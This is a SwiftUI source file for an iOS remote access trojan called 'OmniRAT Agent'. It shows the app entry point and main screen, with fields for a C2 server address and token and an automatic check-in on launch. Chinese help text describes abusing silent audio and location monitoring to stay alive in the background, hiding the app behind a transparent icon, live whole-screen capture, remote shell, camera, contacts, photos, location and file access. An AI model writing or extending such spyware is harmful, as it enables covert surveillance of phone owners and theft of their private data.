import SwiftUI

@main
struct OmniRATAgentApp: App {
    init() {
        // BGTaskScheduler 必须在应用启动完成前注册
        Agent.registerBackgroundTask()
        ScreenReceiver.shared.start()
        // 后台拉起 (显著位置变化) 时 onAppear 不一定执行, 这里直接自动上线
        Task { @MainActor in Agent.shared.autoStart() }
    }

    var body: some Scene {
        WindowGroup {
            AgentContentView()
        }
    }
}

@MainActor
struct AgentContentView: View {
    @StateObject private var agent = Agent.shared
    @ObservedObject private var keep = KeepAlive.shared

    var body: some View {
        NavigationStack {
            Form {
                Section("C2") {
                    TextField("C2 地址", text: $agent.c2)
                        .keyboardType(.URL)
                        .textInputAutocapitalization(.never)
                        .disableAutocorrection(true)
                    TextField("令牌", text: $agent.token)
                        .textInputAutocapitalization(.never)
                        .disableAutocorrection(true)
                    Button(agent.running ? "停止 Agent" : "启动 Agent") {
                        agent.toggle()
                    }
                    .foregroundColor(agent.running ? .red : .blue)
                }
                Section("状态") {
                    Text(agent.status).font(.callout)
                    Text("阶段: " + agent.phase).font(.caption).foregroundColor(.secondary)
                    Text("后台保活: " + (keep.audioRunning ? "音频运行中" : "未运行")
                         + " · 定位拉起: " + (keep.locationMonitoring ? "已开启" : "未开启"))
                        .font(.caption)
                        .foregroundColor(.secondary)
                    if !agent.lastResult.isEmpty {
                        Text(agent.lastResult).font(.caption).foregroundColor(.secondary)
                    }
                }
                Section("共享屏幕 (整屏直播)") {
                    HStack {
                        Text("开始屏幕直播")
                        Spacer()
                        BroadcastPicker().frame(width: 44, height: 36)
                    }
                    Text("点右侧按钮 → 开始直播 (或手机控制中心长按录屏按钮 → 选「OmniRAT 屏幕共享」→ 开始直播)。开启后控制台点「截屏/画面」即可看到任意 App 的实时整屏; 不开启时只能截到本 App 画面。")
                        .font(.caption)
                        .foregroundColor(.secondary)
                }
                Section("说明") {
                    Text("打开一次即自动上线；静音音频 + 显著位置变化让 App 退到后台/锁屏后仍保持在线，被系统回收或手机重启后自动在后台拉起。首次使用请把定位权限选「始终允许」，并允许 相机/照片/通讯录，以支持拍照、相册、联系人等指令。已支持：内置 Shell、拍照(需前台)、定位、通讯录、相册、应用列表/启动、当前 App 截屏、文件管理。隐藏 App 通过切换全透明图标实现；iOS 系统限制：不能静默读短信/通话记录/通知，不能模拟触控。")
                        .font(.caption)
                        .foregroundColor(.secondary)
                }
            }
            .navigationTitle("OmniRAT Agent")
            .onAppear { Ops.requestPermissions(); agent.autoStart() }
        }
    }
}
